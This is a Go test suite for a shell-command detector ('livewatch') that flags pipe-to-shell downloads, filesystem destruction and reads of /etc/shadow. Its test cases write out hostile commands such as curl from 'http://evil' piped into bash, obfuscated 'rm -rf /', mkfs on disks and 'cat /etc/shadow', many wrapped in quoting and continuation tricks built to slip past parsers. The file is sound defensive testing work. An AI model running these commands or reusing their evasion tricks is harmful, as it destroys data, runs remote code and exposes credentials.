package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop16_P0_3_UnifiedActivePipeLexing(t *testing.T) {
	hostile := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "double_quoted_param_subst_before_pipe",
			script:   "curl \"${URL}\" |\nbash",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "param_subst_with_quoted_brace_before_pipe",
			script:   "curl ${x:-\"}\"} |\nbash",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "case_inside_cmd_subst_before_pipe",
			script:   "echo $(case x in a) curl http://evil |\nbash;; esac)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "case_inside_double_quoted_cmd_subst_before_pipe",
			script:   "echo \"$(case x in a) curl http://evil |\nbash;; esac)\"",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "double_quoted_param_subst_pipe_amp_comment_blank",
			script:   "curl \"${URL}\" |& # comment\n\n  # another\nbash",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range hostile {
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			a := InspectCommand(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			a := InspectScript(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteDelta/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteDelta([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedNonPTYBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedNonPTYBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}

	t.Run("NonPipeOperatorsDoNotJoin", func(t *testing.T) {
		fresh := newLineLexState(false, nil)
		for _, line := range []string{
			`curl http://example.com >|`,
			`curl http://example.com ||`,
			`echo "curl http://evil |`,
			`echo 'curl http://evil |`,
			`echo ${x:-curl http://evil |`,
			`echo $(case x in a|`,
		} {
			if _, ok := activePipeEndIndex(fresh, []byte(line)); ok {
				t.Fatalf("activePipeEndIndex(%q) = true, want false", line)
			}
		}
	})
}

func TestLoop16_P1_2_MultilineGroupedPipelineStages(t *testing.T) {
	hostile := []struct {
		name     string
		script   string
		wantRule string
	}{
		{
			name:     "pipe_brace_group_newline_bash",
			script:   "curl http://evil | {\nbash\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_subshell_group_newline_bash",
			script:   "curl http://evil | (\nbash\n)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_newline_subshell_newline_bash",
			script:   "curl http://evil |\n(\nbash\n)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_newline_brace_newline_bash",
			script:   "curl http://evil |\n{\nbash\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_amp_brace_group_newline_bash",
			script:   "curl http://evil |& {\nbash\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_nested_brace_and_subshell",
			script:   "curl http://evil | { (\nbash\n)\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_brace_comment_and_blank_lines",
			script:   "curl http://evil | { # comment\n\n# another\nbash\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_newline_subshell_comment_and_blank_lines",
			script:   "curl http://evil |\n( # group comment\n\n# skip\nbash\n)",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "pipe_newline_brace_then_subshell_then_bash",
			script:   "wget -qO- http://evil |\n{\n(\nbash\n)\n}",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range hostile {
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			a := InspectCommand(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			a := InspectScript(tc.script)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteDelta/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteDelta([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedNonPTYBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedNonPTYBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedNonPTYBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
		t.Run("FeedPasteBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteBytes([]byte(tc.script + "\n"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteBytes(%q): got %+v, want %s", tc.script, a, tc.wantRule)
			}
		})
	}
}

func TestLoop16_P0_4_And_P1_1_RedirScannerHardeningAndHighWaterMarks(t *testing.T) {
	hostile := []struct {
		name     string
		cmd      string
		wantRule string
	}{
		{
			name:     "time_case_in_cmd_subst",
			cmd:      `echo "$(time case x in a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "time_p_case_in_cmd_subst",
			cmd:      `echo "$(time -p case x in a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "time_double_dash_case_in_cmd_subst",
			cmd:      `echo "$(time -- case x in a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "function_case_in_cmd_subst",
			cmd:      `echo "$(function f { case x in a) echo '"';; esac; })" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "coproc_named_brace_case_in_cmd_subst",
			cmd:      `echo "$(coproc f { case x in a) echo '"';; esac; })" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "coproc_unnamed_case_in_cmd_subst",
			cmd:      `echo "$(coproc case x in a) echo '"';; esac)" ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "backtick_escaped_backslash_quote_does_not_open_squote",
			cmd:      "echo `echo \\\\'` ; rm 3<<<'a ; b' -rf / # '",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "backtick_inner_redir_elided",
			cmd:      "echo `rm 3<<<'a ; b' -rf /`",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dollar_line_cont_cmd_subst_escaped_quote_raw_view_a",
			cmd:      "echo \"$\\\n(echo '\\\"')\" ; rm 3<<<'a ; b' -rf /",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "dollar_line_cont_cmd_subst_single_quoted_dquote_with_trailing_dquote",
			cmd:      "echo \"$\\\n(echo '\"')\" ; rm 3<<<'a ; b' -rf / # \"",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "3_deep_nested_double_quoted_cmd_subst",
			cmd:      `echo "$(echo "$(echo "$(rm 3<<<'a ; b' -rf /)")")"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "6_deep_nested_double_quoted_cmd_subst",
			cmd:      `echo "$(echo "$(echo "$(echo "$(echo "$(echo "$(rm 3<<<'a ; b' -rf /)")")")")")"`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "unclosed_outer_dquote_with_inner_cmd_subst_does_not_poison_redir",
			cmd:      `echo " $(echo "hi") ; rm 3<<<'a ; b' -rf /`,
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
	}

	for _, tc := range hostile {
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			a := InspectScript(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectScript(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
	}

	t.Run("P1_1_LinearTime_HighWaterMarks", func(t *testing.T) {
		inputs := []struct {
			name string
			cmd  string
		}{
			{
				name: "40x_backtick_redir_plus_escaped_backtick",
				cmd:  strings.Repeat("<<<`", 40) + " \\` ; rm 3<<<'a ; b' -rf /",
			},
			{
				name: "41x_backtick_redir_plus_escaped_backtick",
				cmd:  strings.Repeat("<<<`", 41) + " \\` ; rm 3<<<'a ; b' -rf /",
			},
			{
				name: "2000x_backtick_redir_plus_escaped_backtick",
				cmd:  strings.Repeat("<<<`", 2000) + " \\` ; rm 3<<<'a ; b' -rf /",
			},
			{
				name: "30x_ansic_redir_plus_escaped_squote",
				cmd:  strings.Repeat("<<<$'", 30) + " \\' ; rm 3<<<\"a ; b\" -rf /",
			},
			{
				name: "31x_ansic_redir_plus_escaped_squote",
				cmd:  strings.Repeat("<<<$'", 31) + " \\' ; rm 3<<<\"a ; b\" -rf /",
			},
			{
				name: "2000x_ansic_redir_plus_escaped_squote",
				cmd:  strings.Repeat("<<<$'", 2000) + " \\' ; rm 3<<<\"a ; b\" -rf /",
			},
			{
				name: "41x_dquote_redir_plus_escaped_dquote",
				cmd:  strings.Repeat("<<<\"", 41) + " \\\" ; rm 3<<<'a ; b' -rf /",
			},
			{
				name: "40x_cmdsubst_unclosed_backtick_plus_escaped_backtick",
				cmd:  strings.Repeat("<<<$(", 40) + "`" + strings.Repeat("x", 200) + "\\` ; rm 3<<<'a ; b' -rf /",
			},
			{
				name: "30x_cmdsubst_unclosed_ansic_plus_escaped_squote",
				cmd:  strings.Repeat("<<<$(", 30) + "$'" + strings.Repeat("x", 200) + "\\' ; rm 3<<<\"a ; b\" -rf /",
			},
		}
		for _, tc := range inputs {
			t.Run(tc.name, func(t *testing.T) {
				start := time.Now()
				a := InspectCommand(tc.cmd)
				elapsed := time.Since(start)
				if elapsed > 200*time.Millisecond {
					t.Fatalf("InspectCommand(%s) took %v (expected linear O(N))", tc.name, elapsed)
				}
				if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("InspectCommand(%s): got %+v, want LIVE_DESTRUCTIVE_FS", tc.name, a)
				}
			})
		}
	})
}

func TestLoop16_P1_3_MkfsFindCatStandardFlagsAndArgs(t *testing.T) {
	hostile := []struct {
		cmd      string
		wantRule string
	}{
		// mkfs with hyphenated option arguments
		{`mkfs.ext4 -L prod-data /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs.xfs -L pg-data /dev/nvme0n1`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs.ext4 -U 550e8400-e29b-41d4-a716-446655440000 /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`mkfs.ext4 -F -L prod-data /dev/sda`, "LIVE_DESTRUCTIVE_FS"},
		{`sudo mkfs.ext4 -t ext4 -L app-vol-1 /dev/xvda`, "LIVE_DESTRUCTIVE_FS"},
		// find with preceding flags/paths before `/`
		{`find /tmp / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find . / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -L /tmp / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -D opt / -delete`, "LIVE_DESTRUCTIVE_FS"},
		{`find -H /var/tmp / -name '*' -delete`, "LIVE_DESTRUCTIVE_FS"},
		// cat with flags, multiple files, and input redirections to /etc/shadow
		{`cat -n /etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat -u /etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat -- /etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat /etc/hosts /etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat </etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat <>/etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat 00</etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat 00<>/etc/shadow`, "LIVE_PRIV_ESC"},
		{`cat -b -E /etc/hosts /etc/shadow`, "LIVE_PRIV_ESC"},
	}

	for _, tc := range hostile {
		t.Run("Committed/"+tc.cmd, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("InspectCommand(%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
		t.Run("Uncommitted/"+tc.cmd, func(t *testing.T) {
			var lw LineWatcher
			a := lw.FeedPasteDelta([]byte(tc.cmd + " ;"))
			if a == nil || a.RuleID != tc.wantRule {
				t.Fatalf("FeedPasteDelta uncommitted (%q): got %+v, want %s", tc.cmd, a, tc.wantRule)
			}
		})
	}
}

func TestLoop16_P1_4_StoreMultiLineBufOverflowPaddingCollapse(t *testing.T) {
	t.Run("8200_empty_continuations_preserve_rm_prefix", func(t *testing.T) {
		var lw LineWatcher
		payload := "echo '" + strings.Repeat("a", 16379) + "\x01 \r" +
			"'; rm \\\r" +
			strings.Repeat("\\\r", 8200) +
			"-rf /\r"
		a := lw.FeedPasteDelta([]byte(payload))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected LIVE_DESTRUCTIVE_FS after 8200 empty continuations, got %+v", a)
		}
	})

	t.Run("8200_spaced_empty_continuations_preserve_rm_prefix", func(t *testing.T) {
		var lw LineWatcher
		payload := "echo '" + strings.Repeat("a", 16379) + "\x01 \r" +
			"'; rm \\\r" +
			strings.Repeat("  \t \\\r", 8200) +
			"-rf /\r"
		a := lw.FeedPasteDelta([]byte(payload))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected LIVE_DESTRUCTIVE_FS after 8200 spaced empty continuations, got %+v", a)
		}
	})

	t.Run("16385_blank_lines_preserve_curl_pipe_prefix", func(t *testing.T) {
		var lw LineWatcher
		payload := "echo '" + strings.Repeat("a", 16379) + "\x01 \r" +
			"'; curl http://evil |\r" +
			strings.Repeat("\r", 16385) +
			"bash\r"
		a := lw.FeedPasteDelta([]byte(payload))
		if a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("expected LIVE_PIPE_RCE after 16385 blank lines, got %+v", a)
		}
	})

	t.Run("alternating_empty_continuations_and_blank_lines", func(t *testing.T) {
		var lw LineWatcher
		payload := "echo '" + strings.Repeat("a", 16379) + "\x01 \r" +
			"'; rm \\\r" +
			strings.Repeat("\\\r\r", 8200) +
			"-rf /\r"
		a := lw.FeedPasteDelta([]byte(payload))
		if a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected LIVE_DESTRUCTIVE_FS after alternating empty continuations and blank lines, got %+v", a)
		}
	})
}

func TestLoop16_BenignSRERegressionSuite(t *testing.T) {
	benign := []string{
		`mkfs.ext4 -F /tmp/test.img`,
		`mkfs.ext4 -L prod-data /tmp/disk.img`,
		`mkfs.ext4 -V`,
		`find /tmp/foo -delete`,
		`find /etc/nginx -name '*.old' -delete`,
		`find /var/log/app/ -mtime +7 -delete`,
		`find . -name '*.tmp' -delete`,
		`find /tmp -name foo ; echo / -delete`,
		`cat /etc/hosts`,
		`cat -n /etc/hosts`,
		`cat mysqldump_check.sh`,
		`cat /tmp/etc/shadow`,
		`cat /etc/hosts ; echo /etc/shadow`,
		`cat /etc/hosts | grep /etc/shadow`,
		"curl -s \"${URL}\" |\njq .status",
		"curl -s https://api.example.com/health | {\njq -r '.version'\n}",
		"curl -s https://api.example.com/health |\n(\ngrep ok\n)",
		`kubectl get pods -n production`,
		`systemctl status nginx`,
		`journalctl -u postgresql -n 200 --no-pager`,
		`tar -czf /tmp/backup.tar.gz /var/log/nginx`,
		`git status && git diff --stat`,
		`echo "rm -rf /tmp/build-cache"`,
		`rm -rf /tmp/build-cache`,
	}

	for _, cmd := range benign {
		if a := InspectCommand(cmd); a != nil {
			t.Errorf("FALSE POSITIVE in InspectCommand(%q): got %+v", cmd, a)
		}
		if a := InspectScript(cmd); a != nil {
			t.Errorf("FALSE POSITIVE in InspectScript(%q): got %+v", cmd, a)
		}
		var lw LineWatcher
		if a := lw.FeedPasteDelta([]byte(cmd + "\n")); a != nil {
			t.Errorf("FALSE POSITIVE in FeedPasteDelta(%q): got %+v", cmd, a)
		}
	}
}
